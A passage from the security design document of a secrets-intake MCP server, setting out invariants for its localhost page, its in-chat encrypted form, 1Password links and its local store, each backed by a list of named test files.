  and ends stored, declined, failed, expired or cancelled.
- Once its time is over a session takes nothing more, though its timer is late
  (the machine slept). A submit whose session ends while it is being decrypted
  (I12), by its time or by a shutdown, stores nothing.
- Submits to one session are serialized, so concurrent submits store once. A
  cancel, or the expiry, that comes while a store is under way waits for it: a
  secret that was stored is reported as stored.

**Proof:** unit, with `TestClock` (`src/intake/IntakeSessions.test.ts`,
`src/intake/sealedSessions.test.ts`), and
the form's own end at the expiry (`src/ui/form/store.test.ts`);
integration over HTTP (`src/intake/localhost.blackbox.test.ts`); e2e
(`test/e2e/intake.test.ts`); redteam-mcp
(`test/redteam/mcp/intake.redteam.test.ts`).

#### I2 — A submitted value goes straight to the provider

A submitted value is never echoed in an HTTP response, a tool result or a log.
The tool result returns the name, the field names, the store it was saved in
and, for a store that expires, the time it is kept until (`storedUntil`)
only; it never contains a reference. On its way in from the in-chat form it
is encrypted (I12).

Once 1Password was given a value and did not say how that ended (a timeout,
an `op` that died), neither the user nor the agent is told that nothing was
stored: not then, and not after a failed retry or a cancel. The form says that
it is not confirmed, and `secret_request` ends as `unconfirmed`.

**Proof:** e2e canary scan (`test/e2e/intake.test.ts`,
`test/e2e/intake.browser.test.ts`); unit (`src/ui/form/update.test.ts`,
`src/ui/form/store.test.ts`: "I2: typed values are absent from every message
and state, however they are printed"; `src/ui/IntakeForm.test.ts`,
`src/intake/validate.test.ts`; a store that may have happened:
`src/provider/onepassword/OnePassword.test.ts`,
`src/intake/IntakeSessions.test.ts`, `src/mcp/intake/intake.test.ts`, and e2e
`test/e2e/intake.test.ts`); integration (`src/intake/localhost.blackbox.test.ts`,
`src/ui/local.browser.test.ts`, `src/ui/form.browser.test.ts`); redteam-intake
(`test/redteam/intake/http.redteam.test.ts`).

#### I3 — The localhost page accepts only its own requests

The localhost page binds `127.0.0.1` on an ephemeral port and refuses every
request that is not addressed to it from its own origin.

- It refuses any request whose `Host` is not exactly `127.0.0.1:<port>`, so
  `localhost` and rebinding names are refused.
- It refuses any `POST` whose `Origin` is not exactly its own (missing and
  `null` are refused), and any cross-origin fetch metadata. Its own page
  posts with `mode: "cors"`: in any other mode, `same-origin` included, a
  `no-referrer` POST carries `Origin: null` by the Fetch standard, and in
  Firefox and WebKit it does. The page's requests still go to its own origin
  only (`connect-src 'self'`, I4) and follow no redirect.
- It sends no CORS headers, accepts `POST` with a JSON content type only, and
  caps the body at 1 MiB and the header block at 16 KiB.
- While the page is open, no other process receives connections addressed to
  `127.0.0.1:<port>`. Linux refuses any second bind of the port. macOS lets a
  socket bound to the wildcard address (`0.0.0.0`, `::`) share it, but
  delivers loopback connections to the page's own, more specific, socket.

**Proof:** integration, black-box HTTP on Node and Bun
(`src/intake/localhost.blackbox.test.ts`), and the real page in Firefox and
WebKit, whose requests must carry its own origin and be accepted
(`src/ui/engines.browser.test.ts`); redteam-intake
(`test/redteam/intake/http.redteam.test.ts`,
`test/redteam/intake/ui.browser.redteam.test.ts`).

#### I4 — Strict response headers

Intake responses carry `Cache-Control: no-store`, `Referrer-Policy:
no-referrer`, `X-Content-Type-Options: nosniff`, `X-Frame-Options: DENY`,
same-origin COOP and CORP, and a CSP of `default-src 'none'` with script and
style by per-response nonce, `font-src data:`, `connect-src 'self'`,
`form-action 'none'`, `base-uri 'none'`, `frame-ancestors 'none'`. The MCP
App document's own `<meta>` CSP allows its one script and one style by hash
and `'none'` for everything else, fonts included.

- `font-src data:` is on the localhost page only, and there for one
  purpose: the fonts the UI build embeds in its stylesheet (Public Sans
  and Roboto Mono, `data:font/woff2;base64,...` URLs in `@font-face` rules,
  `scripts/build-ui.ts`). No request is ever made for a font, and no other
  font source (`'self'`, a host, `https:`) is allowed.
- It admits no other font: styles are still allowed only by nonce, with no
  `'unsafe-inline'`, so nothing but the built stylesheet can declare an
  `@font-face`. The build fails on any `url(` in that stylesheet other than
  an embedded woff2 font, and on any other way for CSS to fetch (`@import`,
  image functions, and outside a string any CSS escape but a backslash
  before ASCII punctuation, which can spell no function's name). It fails on
  any control character but a tab and LF, too: to CSS a CR or a form feed is
  a line break, which ends a string and would leave the rest of it active.
- Nothing adds a `<style>` or `<script>` element, an inline `style` attribute
  or a CSS rule while a document runs: the form uses no component that
  injects styles, and no library is given the nonce. The build refuses
  scripts that make HTML or code from text, set an inline handler or style,
  or hold a URL (`scripts/ui-safety.ts`). What React DOM and Base UI bring of
  that kind, without the form ever reaching it, is allowed by the exact code
  around it and by how often it occurs, each with its reason, so one more of
  the same kind fails the build; our own sources get no allowance.
- A `data:` font fetches nothing and is not script: it cannot reach the
  network, read the page, or run code. The fonts' bytes are fixed at build
  time from pinned packages and are hashed build inputs.
- The MCP App embeds no font, and its stylesheet has no `url(` at all (the
  build fails otherwise). A host following the MCP Apps default CSP for a
  resource without `ui.csp` has no `font-src`, so it would block `data:`
  fonts, and the specification has no way to ask for them alone (I5: the
  resource declares no `ui.csp`). The App's font stacks name Public Sans
  first and fall through to the system fonts.

**Proof:** integration, black-box HTTP on Node and Bun
(`src/intake/localhost.blackbox.test.ts`: the exact policy, and "I4: fonts
only from data: (the ones the build embeds in the page's style element), no
other font source"); the built documents (`src/ui/assets.bun.test.ts`: the
App's policy and stylesheet, "I4: the localhost page's stylesheet embeds
exactly the bundled fonts as data: URLs, byte for byte, and the font files
are hashed inputs"; `src/ui/ui-safety.bun.test.ts`: each check on the scripts
refuses, "I4: a sink beside the ones React DOM has is refused, also one
spelled exactly like them: each allowance is counted", and "I4: every
allowance has a reason, still occurs in both bundles, and is needed");
real-browser tests that fail on any CSP violation or
request: the localhost page under its real headers, asking Chromium which
fonts drew every element (`CSS.getPlatformFontsForNode`,
`bundledFontProblems` in `test/support/ui/browser.ts`;
`src/ui/real-server.browser.test.ts`, `src/ui/local.browser.test.ts`),
the App under the specification's default host CSP ("I4: the App
embeds no font: ...", `src/ui/mcp.browser.test.ts`), and both, watched from
before the document is parsed ("I4: in the localhost page the form adds no
style or script element, no inline style and no CSS rule, whatever it shows,
and violates no CSP", and the same in the MCP App,
`src/ui/form.browser.test.ts`); unit
(`src/ui/page.test.ts`); redteam-intake
(`test/redteam/intake/http.redteam.test.ts`; the build's stylesheet check,
`test/redteam/intake/cli-build.redteam.test.ts`).

#### I5 — The token is the only key, and ended tokens look alike

The submit tool is app-only and also requires the session token.

- The token travels only in the `_meta` of the `secret_request` result (never
  in `content` or `structuredContent`) or in the localhost URL.
- Unknown, expired, used, cancelled and confirming tokens are
  indistinguishable on every endpoint: same status, body and headers.
- `secret_submit` parses its raw arguments itself: every malformed shape gets
  one fixed answer, before the token is looked up, and no argument is logged
  at any log level.
- `secret_submit`, the App and its place in `secret_request`'s description are
  listed only for a client that supports MCP Apps, so that others do not tell
  the model of a form it has nothing to do with. What is not listed still
  answers a call: the token protects the form, not the list.
- A token works on its own path only, for a cancel too: to the localhost page's
  endpoints an in-chat session's token is an unknown one, and to `secret_submit`
  a page's is.

**Proof:** e2e, every emitted byte searched for the token
(`test/e2e/intake.test.ts`, `test/e2e/mcp.test.ts`); integration over HTTP
(`src/intake/localhost.blackbox.test.ts`) and in a real browser
(`src/ui/mcp.browser.test.ts`); unit (`src/mcp/intake/intake.test.ts`,
`src/mcp/intake/args.test.ts`, `src/intake/sealedSessions.test.ts`,
`src/ui/mcp/bridge.test.ts`); redteam-mcp
(`test/redteam/mcp/intake.redteam.test.ts`).

#### I6 — No overwrite without an explicit approval that says so

Intake never overwrites an existing secret without an explicit user approval
that says so.

- The approval is the yes/no form (default false) naming the secret, the
  store it is in (1Password with its vault; the local store with the current
  expiry), the fields the form asks for, and the item's other fields as far
  as its metadata shows them.
- It says the overwrite replaces the whole item, so every field not asked for
  is removed, including fields the metadata does not show: first among the
  explanations, and in a long prompt also on its third line (C3). The message
  names the fields known to be removed "and maybe more" in either form. The
  form says the same before anything is submitted.
- The session then offers only that store (I11): an overwrite never moves a
  secret to the other store.
- The approval waits for its turn (C6), and the secret is looked up again
  right before it is shown.
- Every other answer, and a client that cannot show the approval, leaves the
  secret untouched.
- In 1Password, an approved overwrite edits the item in place, so the
  provider's history keeps the old version. The tags it writes replace those
  of the item, so that no link the overwrite replaced stays (L1). An `op`
  older than 2.33.0 adds them instead: `op --version` is asked before the
  first call, and an `op` that is older, or does not say, is not used at all.
- In the local store, an approved overwrite replaces the entry file
  atomically (T3) and keeps no history; the approval says so instead of
  1Password's history sentence. The overwrite sets a new lifetime (T4).

**Proof:** unit (`src/approval/prompt.test.ts`,
`src/intake/IntakeSessions.test.ts`, `src/ui/form/update.test.ts`,
`src/ui/IntakeForm.test.ts`,
`src/provider/onepassword/OnePassword.test.ts`; `secrets add`'s own
confirmation, `src/cli/commands/add.test.ts`); e2e
(`test/e2e/intake.test.ts`, `test/e2e/local-store.test.ts`,
`test/e2e/cli.test.ts`; an item changed while its overwrite waits,
`test/e2e/approval-gate.test.ts`); redteam-mcp
(`test/redteam/mcp/intake.redteam.test.ts`,
`test/redteam/mcp/storage.redteam.test.ts`).

#### I7 — The localhost port is never released early

The localhost server starts on demand and stays bound until the latest expiry
of every URL it handed out, answering `gone` for ended sessions; then it
stops. While `secrets` runs it never releases a port that a still-valid URL
points to.

**Proof:** unit, with `TestClock` (`src/intake/IntakeServer.test.ts`);
integration on Node and Bun (`src/intake/localhost.blackbox.test.ts`,
`src/ui/real-server.browser.test.ts`); redteam-intake
(`test/redteam/intake/http.redteam.test.ts`).

#### I8 — Form-mode elicitation never collects a value

A secret value is never collected through form-mode elicitation. Values enter
only through the MCP App form or the localhost page. Form-mode elicitation is
used for yes/no approvals only, and a malformed reply is handled without
logging its content, in every MCP revision. There are three approvals (run, overwrite, link), all
with the same schema: one boolean, whose label is fixed text per approval and
whose description is the prompt's note (C3).

**Proof:** e2e, redteam-mcp and redteam-process: the harness checks every
form-mode elicitation of every test for exactly one required boolean
`approve` with default false and one of the fixed labels
(`formSchemaProblem` in
`test/support/e2e/harness.ts`), plus `test/e2e/intake.test.ts`; unit
(`src/approval/Approval.test.ts`, `src/approval/elicit.test.ts`,
`src/approval/linkPrompt.test.ts`).

#### I9 — The intake documents keep values in the inputs only

The intake documents make no third-party requests and run under a strict CSP.

- Typed values exist only in the inputs and in `Redacted` state: never in the
  URL, storage, cookies, `history.state`, `window.name` or the console.
- In an input or textarea, a value is only the control's own text (its
  `value` property): never an attribute, a text node or part of the page's
  markup. React copies a controlled input's value into all of those, so the
  text controls are uncontrolled: typed text becomes a `Redacted` in the event
  handler, and the form writes a value to its control itself
  (`src/ui/form/valueControl.tsx`, the only place that does).
- React is given no value, not even a `Redacted` one: it keeps props and
  state of earlier renders, so what it was given stays reachable after the
  form has dropped it. The Model, which holds the values, is private to
  the store (`src/ui/form/store.ts`); what is drawn is a `ViewState`
  (`src/ui/form/viewState.ts`), which says of a value only what the form shows
  (its line count, its problem, whether it is a reference). A control reads
  its own field's value from the store when it has to be written. React DOM's
  change tracking still holds a copy of a control's current text in a closure
  on the control, which emptying the control empties.
- A control is written only when its field's value changed in another way than
  by typing into it, and when it appears, is disabled or is enabled. So text
  that a password manager puts into several controls before it tells the page
  of any is kept in all of them.
- The browser saves none of it in its profile. Browsers write the text of a
  page's controls to disk, to bring it back after a restart: Chromium within
  seconds and again when the tab is closed. It leaves out a password input,
  and a control whose `autocomplete` is off (`new-password` counts as on). So
  the whole form is `autocomplete="off"`, and so is every control whose text
  can be read: a value that is shown, one that is not secret, a reference and
  a textarea. Show and Hide change the attribute and the type in one step.
  Only the password input of a hidden value says `new-password`, because
  Chromium ignores `off` when it fills in a login it has saved for the same
  address. Tested in Chromium. Firefox has the same rules in its source, but
  this is not tested there, nor in Safari. Not covered: what the operating
  system writes of the browser's memory (swap, a crash report).
- A reference the user types is handled like a value (inputs and `Redacted`
  state only) until it is submitted.
- They are cleared after a final outcome and on `pagehide`; they are kept
  while the tab is merely in the background, so the user can copy a value
  from their password manager. Clearing empties every input and textarea in
  the same call, before the page draws the change, and a control that is
  removed from the page is emptied too.
- Once they are cleared, no JavaScript object of the document holds a typed
  value any more: after its next garbage collection it is gone from the
  JavaScript heap. The one exception is a submit that is still under way when
  the page is hidden: it keeps the values it sends until it is answered or
  has failed. Not covered: when the engine collects, and copies outside the
  JavaScript heap (the browser's own memory for a control's text, its undo
  history or a request body; the clipboard), which no script can clear.
- The in-chat form acts only on messages from its parent window, and what the
  user entered leaves it only encrypted (I12).
- Agent-supplied text (the reason, the name, field names) is rendered as inert
  text with control and bidi characters neutralized.
- A value of several lines (a private key) enters only by a paste: a paste
  whose text has a line break (CR or LF) before its end (trailing ones are a
  copied line's own) into a value field is taken by the form, never left to
  the single-line `<input>`, which would drop the line breaks. The field's
  value becomes the pasted text's canonical form (every CR LF and lone CR
  turned into LF, exactly one final LF, nothing else changed:
  `src/domain/lines.ts`), replacing what was there, and the field becomes a
  multi-line field. That message is the only one that carries pasted text.
- While such a field is secret and hidden, the DOM holds no text control
  and no part of its value (no hidden textarea, attribute, title or ARIA
  text): only a focusable row "Hidden value, N lines" with Reveal and Clear,
  which takes a paste too. Revealed, or with Secret unticked, it is a
  `<textarea>` (no autocomplete, spellcheck or password-manager fill; Enter
  is a line break, never a submit; a paste there is the browser's own,
  inserted at the caret). The line count is shown to the user in
  the form and nowhere else; the paste is announced as "N lines pasted; the
  value is hidden.". The submit sends the canonical value (a single-line
  value if it was edited down to one line); the checks (required, too long,
  too short, characters) run on that form.
- A field in link mode stays one line: a paste of several lines there is
  cancelled, the field keeps its value and shows "A reference is one line."
  (`aria-invalid`, `aria-describedby`), and the form does not submit until
  the field is edited.

**Proof:** heap snapshots of the real document in both hosts, taken after a
forced garbage collection (`test/support/ui/heap.ts`): canaries typed into a
secret, a plain, a link-mode and a revealed multi-line field are all found
while the form is being edited, and none of them after it: integration
(`src/ui/memory.browser.test.ts`: "I9: after "Stored" no typed value is left
in it" and the same for Cancel, the expiry and every other final outcome the
host can show;
"I9: after pagehide no typed value is left in it, though the form is still
there"; "I9: after pagehide during a submit no typed value is left in it once
the submit is answered"); that no state of the form gives React a value: unit
(`src/ui/form/viewState.test.ts`: "I9: no state of the form puts a typed value
into it, as text or as a Redacted"; `src/ui/form/store.test.ts`: "I9: the
engine's record of the last match (RegExp.input) holds no value once the form
holds none");
real-browser tests in both hosts that look for typed canaries in
every attribute, text node and the markup, and for canaries and any
`Redacted` through the props and state React keeps on the elements
(`valueTraces`, `test/support/ui/traces.ts`), and at the
controls themselves after the form has ended: integration
(`src/ui/form.browser.test.ts`: "I9: in the localhost page a typed value is
only in its control's own text: in no attribute, text node or markup, and
React's props and state hold neither it nor a Redacted, for a secret, a
revealed, a plain, a link-mode and a multi-line field", "I9: in the localhost
page, pagehide empties every input and textarea at once, and the form shows
none of it again", "I9: in the localhost page filling every field first and
only then telling the page of each keeps them all", all also in the MCP App;
"I9: the browser writes no value to its profile: typed, shown, hidden again,
of several lines, not secret or a reference; after storing, cancelling, a
reload, closing the tab and closing the browser; in both hosts",
`src/ui/profile.browser.test.ts`, which searches the files of a profile on
disk and must find the text of ordinary controls there;
"I9: "Stored" leaves every input and textarea empty" and the same for every
other final outcome);
real-browser tests whose runtime guards fail on any use of storage,
cookies, history state, `window.name`, eval, or any request but the page's own:
integration (`src/ui/local.browser.test.ts`; for values of several lines,
a real Ctrl+V in Chromium: "I9: a real paste of several lines (Ctrl+V) into
a secret field leaves no text control and no line in the DOM while hidden,
only a summary row with the line count; the row takes another paste;
Reveal shows a textarea where Enter adds a line and a paste is inserted
at the caret; the submit sends the canonical value; a single line with a trailing line break pastes as
usual", "I9: Clear returns a multi-line field to an empty, focused
single-line input; unticking Secret on a hidden one shows the textarea",
and in the MCP App `src/ui/mcp.browser.test.ts`: "I9: in the App too, a
real paste of several lines leaves no line in the DOM while hidden, the
frame reports its new height when the textarea appears and goes, and the
submit sends the canonical value"), unit (`src/domain/lines.test.ts`;
`src/intake/validate.test.ts`: "S9: a value with a CR LF line ending (I9:
the form sends LF only) is refused as invalid_characters";
`src/ui/form/update.test.ts`: "I9: a paste of several lines makes a
multi-line field holding the canonical value; it stays one while edited and
is submitted canonical, as a single-line value if edited down to one line";
the markup, `src/ui/IntakeForm.test.ts`; that listeners hear of a cleared
value at once, `src/ui/form/store.test.ts`), integration for the paste
handler (`src/ui/form.browser.test.ts`: "I9: while a multi-line secret is
hidden the DOM has no text control and no part of the value: a focusable
summary row with the line count, Reveal and Clear, the fixed helper text,
and the announcement", "I9 L2: in link mode a paste of several lines is
cancelled: the input keeps its reference and shows the fixed problem
(aria-invalid, described by it), and the text is nowhere", "I9 S5: the
checks run on the canonical value of a paste: too short, too long, a NUL",
"I9: a single-line paste, with or without a trailing line break, is the
browser's own"), e2e
(`test/e2e/intake.browser.test.ts`; `test/e2e/local-store.test.ts`: the
pasted value of several lines stored through the real localhost page and
run), redteam-intake
(`test/redteam/intake/ui.browser.redteam.test.ts`); the UI build's checks
(`test/redteam/intake/cli-build.redteam.test.ts`).

#### I10 — The page authenticates the server before it sends a value

The localhost page authenticates the server before it sends any value.

- Each session has a 256-bit page key that travels only in the page the server
  serves.
- Before submitting, the page sends a fresh random challenge and sends nothing
  unless the reply carries an HMAC-SHA-256 proof under that key.
- Every reply that reports an outcome is authenticated the same way, so a
  listener that echoes or replays can neither collect values nor make the page
  claim an outcome. That includes `confirming` (a submit that carries a link,
  waiting for the link approval).
- When values were sent but no authenticated answer came back, the page says
  it could not confirm the store and never later claims nothing was stored.

**Proof:** unit (`src/ui/proof.test.ts`, `src/ui/form/update.test.ts`,
`src/ui/form/store.test.ts`, `src/ui/IntakeForm.test.ts`);
integration in a real browser against the real server on Bun and Node, with an
echoing listener taking the freed port (`src/ui/real-server.browser.test.ts`,
`src/ui/local.browser.test.ts`) and over HTTP
(`src/intake/localhost.blackbox.test.ts`); e2e
(`test/e2e/intake.browser.test.ts`).

#### I11 — Where and for how long is the user's choice

No tool argument sets or suggests the store or the lifetime.

- The form offers the enabled stores (only the existing one for an
  overwrite, I6) with the configured default selected, and a lifetime only
  for a store that expires: presets (1 hour, 24 hours, 7 days) and the
  configured default, with the default selected; no free-form duration.
- The submit carries the choice. The server accepts only a store the session
  offered and a whole-second lifetime within its bounds (T4); anything else
  is a malformed submit that stores nothing and keeps the session (I1).
- `secret_request` refuses a `provider` or `ttl` argument like any unknown
  argument.

**Proof:** unit (`src/mcp/intake/args.test.ts`, `src/intake/validate.test.ts`,
`src/intake/IntakeSessions.test.ts`, `src/mcp/intake/intake.test.ts`,
`src/ui/form/update.test.ts`, `src/ui/IntakeForm.test.ts`,
`src/ui/session.test.ts`, `src/ui/page.test.ts`,
`src/ui/browser/wire.test.ts`); integration in a real browser
(`src/ui/local.browser.test.ts`, `src/ui/mcp.browser.test.ts`) and over HTTP
(`src/intake/localhost.blackbox.test.ts`); e2e (`test/e2e/intake.test.ts`,
`test/e2e/local-store.test.ts`); redteam-core, lifetimes refused before
anything is written (`test/redteam/core/localstore.redteam.test.ts`);
redteam-mcp (`test/redteam/mcp/storage.redteam.test.ts`).

#### I12 — The in-chat form sends only what this server process can read

What the user enters in the in-chat form (the MCP App) is encrypted in the
form for the server process that asked for it. The MCP client relays it, and
may log it, as ciphertext. The server accepts nothing else.

- Each in-chat session has a P-256 key pair of its own. The private key cannot
  be exported, stays in the server's memory and is dropped as soon as no
  submit can come any more: when the session ends or its token is spent. The
  public key goes to the form beside the token, in the result's `_meta`.
- A submit is one HPKE message (RFC 9180, base mode,
  DHKEM(P-256, HKDF-SHA256), HKDF-SHA256, AES-128-GCM) under an ephemeral key
  made for it alone, a retry included. It is bound to its purpose (a
  versioned label) and to the session's token, so it opens for no other
  session.
- Everything the user entered or chose is inside: the values, the references,
  which fields they are for, whether each is secret, the store and the
  lifetime. In the clear are the token and that this is a submit or a cancel.
- It is padded to a multiple of 4096 bytes before it is encrypted, so its
  length tells only how many such blocks the whole form fills: one, unless
  the values are long. The height the form reports to the client does not
  depend on a value's length or line count either.
- `secret_submit` takes exactly `{ token, sealed: { enc, ct } }` or
  `{ token, cancel: true }`. A submit in the clear gets the answer of any
  malformed one (I5) and stores nothing. A submit that does not open, or
  opens to something malformed, gets the same answer without a reason. It
  does not spend the token, like any submit that fails validation (I1).
- The form fails closed. If its document has no WebCrypto (a client that shows
  it outside a secure context), if a trial encryption fails, or if the key is
  missing or not a point on the curve, it takes no input. It says so and names
  a way to store the secret without the form. There is no submit in the clear
  to fall back to.

What a client that logs everything can still learn:

- the secret's name and field names (it asked for them), the token and the
  public key;
- when the user submits or cancels, and the number of blocks;
- what the form shows, as far as its height tells: an error, the link choice,
  a field of several lines, whether a field is marked secret, and which store
  is selected (its sentence and its lifetime picker);
- the server's answer: the outcome, for a stored secret its store and until
  when it is kept (`storedUntil`), and for a refused one the field's problem
  (`too_short`), never a value;
- the references of a submit with a link: the approval prompt shows them, and
  the client renders it, whatever the user then answers (L1).

A client that holds the token can also send again, while the session is still
open, a submit the form made; it stores what the user typed, or nothing. A
malicious client is out of scope: see
[What this does not protect](#what-this-does-not-protect).

**Proof:** the RFC's own test vectors (appendix A.3.1) and every refusal, on
Node and on Bun: unit (`src/domain/hpke.test.ts`), integration
(`src/domain/hpke.bun.test.ts`); the sealed submit against a second
implementation on `node:crypto` (`test/support/intake/seal.ts`), its binding,
padding and limits: unit (`src/domain/sealedSubmit.test.ts`); sessions, and
that the private key is garbage after each way a session ends: unit
(`src/intake/sealedSessions.test.ts`); the arguments and the fixed text: unit
(`src/mcp/intake/args.test.ts`, `src/mcp/intake/intake.test.ts`,
`src/ui/mcp/cannotEncrypt.test.ts`); the real form in a real browser, with
every message it sends the client collected, for a value, several lines, a
link, an overwrite and a retry, and with no usable WebCrypto or key:
integration (`src/ui/mcp.browser.test.ts`); the same in Firefox and WebKit,
and in every kind of frame a client may use: integration
(`src/ui/engines.browser.test.ts`); against the real server: e2e
(`test/e2e/intake.test.ts`, `test/e2e/intake.browser.test.ts`,
`test/e2e/local-store.test.ts`), where the scan after every test covers each
`secret_submit` the client sent (`test/support/e2e/harness.ts`).

### Links

A secret's field can be a link: it reads a field of an existing item in
another vault (1Password: `op://vault/item/field`) each time an approved
command needs it. Only secrets stored in 1Password can carry links; the local
store has none.

#### L1 — Only the user links, and only after an approval that says so

A field becomes a link only when the user chooses "link" for it in the intake
form and then accepts a form-mode approval. The approval names the secret,
the store the link is stored in (1Password with its vault), each linked field
with its exact reference,
the fields stored as typed values, and whether it replaces an existing
secret. The message itself says to decline links the user did not choose, on
the last line of a short prompt and the third of a long one (C3), and the
explanations say so first. They also say that every command the user approves
with that secret receives the linked item's current value.

- No tool argument creates, changes or names a link target.
- The approval comes after the submit; the token is spent by then. Before it,
  no provider call touches the linked item.
- The approval is asked only inside a tool call the client has in flight: on
  the MCP App path the App's own `secret_submit` call, never a
  `secret_request` call; on the localhost path a `secret_request` call for
  the name (the page's submit is not a tool call). In MCP 2026-07-28 the
  question ends that call, and the same call brings the answer (C7). If the
  client hands the question to the App instead of the user, the form says that
  the submit is not confirmed, never that it was stored, and nothing is stored.
- It waits for its turn (C6). If that takes too long nobody is asked and
  nothing is stored: on the App path the session ends as declined, on the
  localhost path the next `secret_request` for the name asks.
- Decline, cancel, `approve: false`, any other reply, a timeout, the session
  expiring or being cancelled first, and a client without form elicitation
  all store nothing. The form does not offer linking to a client that cannot
  show the approval.
- A link is offered and accepted only for a store with a reference syntax
  (1Password). A submit that marks a field as a link for the local store is
  refused (`link_not_allowed`) and stores nothing.

**Proof:** e2e, with a snapshot of the fake `op`'s call log at the link
prompt (`test/e2e/intake.test.ts`, `test/e2e/intake.browser.test.ts`); unit,
with `TestClock` (`src/intake/IntakeSessions.test.ts`), the prompt
(`src/approval/linkPrompt.test.ts`), and the provider contract
(`test/support/provider-contract.ts`); integration in a real browser
(`src/ui/mcp.browser.test.ts`, `src/ui/real-server.browser.test.ts`);
redteam-mcp (`test/redteam/mcp/intake.redteam.test.ts`,
`test/redteam/mcp/elicitation.redteam.test.ts`,
`test/redteam/mcp/requeststate.redteam.test.ts`, and the independent
reviewer's `test/redteam/mcp/links.redteam.test.ts`); redteam-core (the
reviewer's `test/redteam/core/links.redteam.test.ts`).

#### L2 — A link is never inferred

Text becomes a link only when the submit marks that field as one
(`{ "reference": ... }`). A value that parses as a reference is stored as a
value. The form marks no field as a link without the user's choice, and
requires a choice when a field's text starts with the provider's reference
prefix.

**Proof:** unit (`src/intake/validate.test.ts`, `src/ui/form/update.test.ts`,
`src/ui/IntakeForm.test.ts`, `src/ui/session.test.ts`, `src/ui/page.test.ts`,
`src/ui/browser/wire.test.ts`); integration over HTTP
(`src/intake/localhost.blackbox.test.ts`) and in a real browser
(`src/ui/local.browser.test.ts`, `src/ui/mcp.browser.test.ts`,
`src/ui/real-server.browser.test.ts`); e2e
(`test/e2e/intake.browser.test.ts`); redteam-mcp
(`test/redteam/mcp/intake.redteam.test.ts`).

#### L3 — References are parsed strictly, re-checked when read back, and shown only in prompts

A 1Password reference is `op://VAULT/ITEM/FIELD` or
`op://VAULT/ITEM/SECTION/FIELD`:

- each segment is 1 to 100 characters of `[A-Za-z0-9 _.-]`, without leading
  or trailing spaces, without two spaces in a row (a doubled space is
  easy to miss; name such an item by its ID), not starting with `-`,
  and not made only of dots;
- the vault segment also matches the vault-name rule;
- surrounding ASCII whitespace is trimmed; the scheme is matched in any
  letter case and stored as `op://`; the whole is at most 200 characters;
- there is no query, fragment or percent-escape.

Anything else is refused at intake, at the provider boundary, and when read
back from the provider's metadata (an unreadable link is listed as invalid
and refuses every run). The stored form carries its own length (1Password:
`secrets/link/<field>/<N>x<hex>`, `<N>` the length of `<hex>`), so a stored
link cut short is invalid, never a shorter valid reference. A reference is shown only in approval prompts, quoted
with C3's escaping, and never in a tool result, an error or a log.

**Proof:** unit, with a refusal table and a round-trip property
(`src/provider/onepassword/reference.test.ts`), hostile tags
(`src/provider/onepassword/OnePassword.test.ts`, `src/provider/InMemory.test.ts`,
the provider contract `test/support/provider-contract.ts`), the prompt
(`src/approval/prompt.test.ts`), the run handler (`src/mcp/run.test.ts`) and
the listing (`src/mcp/tools.test.ts`), intake (`src/intake/validate.test.ts`)
and the link prompt (`src/approval/linkPrompt.test.ts`); e2e
(`test/e2e/run-prompt.test.ts`); redteam-core
(`test/redteam/core/provider.redteam.test.ts`, whose link section is the
feature author's, and the independent reviewer's
`test/redteam/core/links.redteam.test.ts`); redteam-mcp
(`test/redteam/mcp/prompt.redteam.test.ts`, and the reviewer's
`test/redteam/mcp/links.redteam.test.ts`).

#### L4 — One hop, into allowed vaults only

A link points to one field of one item in a vault listed in
`SECRETS_LINK_VAULTS` (default: none, which turns linking off), never into the
configured vault, under any of its names.

- Resolving reads that item only, and nothing but that field leaves
  `resolve` (C2). A target that changed between its check and its reading is
  not used.
- These fail closed with fixed text naming the secret and field: a target
  vault that is unreachable; an item missing or ambiguous (P5); a field
  missing or ambiguous; a field of type OTP; a target that itself carries a
  link.
- A link is never followed further.
- `SECRETS_LINK_VAULTS` is server configuration. An invalid entry (one a
  reference could not name), a repeated entry, more than 16 entries, or the
  configured vault itself (in any letter case) refuses to start (fixed text,
  exit 78). That start-up check compares the two settings as written: it
  cannot tell that a vault name and a vault ID are the same vault without
  asking the provider.
- So every use checks again: storing or resolving a link fails
  (`not-allowed`) when any item the link vault's listing returns belongs to
  the configured vault, judged by that item's own vault ID and name against
  `SECRETS_VAULT` (ignoring case) and against the configured vault's ID when
  known. This holds even while the configured vault lists no secret.
- Storing a link checks only that the target item exists, is unique and is
  not itself a link; the field is checked when the link is resolved.
- A reference that names a section matches only a field whose section the
  provider reports in a shape it can read (1Password: the field's section has
  a string `id`, and the item's `sections` a string `label` for it); otherwise
  the field is not found. Section information it cannot
  read never breaks the reading of plain (non-link) fields.

**Proof:** unit (`src/provider/onepassword/reference.test.ts`,
`src/provider/onepassword/OnePassword.test.ts`, `src/provider/InMemory.test.ts`,
`src/guard/Exclusive.test.ts`, the provider contract
`test/support/provider-contract.ts`, `src/provider/onepassword/linkVaults.test.ts`,
`src/cli/config.test.ts`, `src/mcp/run.test.ts`); e2e, including the
start-up refusal (`test/e2e/mcp.test.ts`, `test/e2e/run-approval.test.ts`,
`test/e2e/intake.test.ts`); redteam-core
(`test/redteam/core/provider.redteam.test.ts`, whose link section is the
feature author's, and the independent reviewer's
`test/redteam/core/links.redteam.test.ts`).

### Local store

The built-in store, the default: one owner-only file per secret in a private
per-user directory, every entry expiring (default 24 hours, at most 7 days).
It is protected by file permissions only: every program running as the user
can read it (C3, [What this does not protect](#what-this-does-not-protect)).
The user, never the agent, chooses it and the lifetime (I11).

#### T1 — A private directory, checked every time

The store is `store` inside the per-user lock directory (X6), never a path
of its own (`localStoreDir` in `src/cli/layers.ts`). When the lock anchors
in a runtime directory it is `<runtime dir>/secrets/store`: the runtime
directory is `$XDG_RUNTIME_DIR` when that is a private directory (on any
platform), else, on Linux, `/run/user/<uid>` (normally memory-backed, usually
cleared at logout and reboot). Otherwise it is `~/.local/state/secrets/store`
(Linux) or `~/Library/Application Support/secrets/store` (macOS), under the
home directory from the user database. `XDG_RUNTIME_DIR` is not a setting of
the store, but the store follows it through the lock directory: processes
started with different values use different stores
([Known gaps](#known-gaps-in-the-proof)).

- Before every operation it must be a real directory, not a symbolic link,
  owned by the user, with no group or other permissions, opened
  `O_DIRECTORY|O_NOFOLLOW` and re-checked with `fstat` (same device and
  inode, owner, mode).
- A running server's store keeps its path when the system removes the runtime
  directory (logout) and makes a new one (login), while the lock may move (X6).
  Between the two the store is unavailable; afterwards it is a new, empty one,
  the same that a server started then uses. An earlier secret is then not
  found: never another value in its place.
- Otherwise the local store is unavailable with fixed text, and nothing is
  read or written. It is never repaired: a loose directory may already have
  been read.
